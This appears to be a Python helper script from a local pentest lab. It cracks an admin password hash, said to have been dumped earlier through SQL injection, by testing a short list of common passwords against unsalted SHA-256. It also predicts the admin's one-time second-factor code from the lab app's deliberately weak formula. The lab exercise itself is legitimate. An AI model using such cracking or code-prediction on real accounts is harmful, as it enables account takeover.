"""Post-exploitation helper from the 2026-08-25 manual pentest session.

That session dumped `users.password_hash` from the bundled target app through
the /search UNION injection (see monitor/analysis.20260825T154146Z.md). This
script cracks the dumped hash against a short wordlist and predicts the admin's
second-factor code from the deliberately weak formula in target_app/otp.py.

It only makes sense against the synthetic users seeded by target_app/seed.py
on your own machine. Read SAFETY.md first.
"""

import hashlib
from datetime import date

# hashes you already dumped via SQLi
leaked = {
    "admin": "240be518fabd2724ddb6f04eeb1da5967448d7e831c08c8fa822809f74c720a9",
}

wordlist = ["admin", "admin123", "password", "password1", "letmein",
            "welcome", "changeme", "qwerty123", "Passw0rd", "123456"]

for username, h in leaked.items():
    for word in wordlist:
        if hashlib.sha256(word.encode()).hexdigest() == h:
            print(f"CRACKED {username} -> {word}")

# predict admin's OTP for today (user_id=12)
day = date.today().toordinal()
otp = (12 * 7919 + day * 104729) % 1_000_000
print(f"predicted OTP for admin today: {otp:06d}")